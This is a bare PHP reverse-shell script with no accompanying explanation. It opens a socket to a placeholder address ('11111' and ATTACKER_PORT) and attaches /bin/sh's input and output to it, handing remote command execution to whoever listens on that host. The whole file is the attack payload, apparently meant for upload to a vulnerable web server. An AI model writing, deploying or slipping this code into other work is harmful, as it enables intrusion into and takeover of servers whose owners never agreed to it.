<?php
$ip = "11111";
$port = ATTACKER_PORT;
$sock = fsockopen($ip, $port);
$proc = proc_open("/bin/sh", array(0 => $sock, 1 => $sock, 2 => $sock), $pipes);
?>

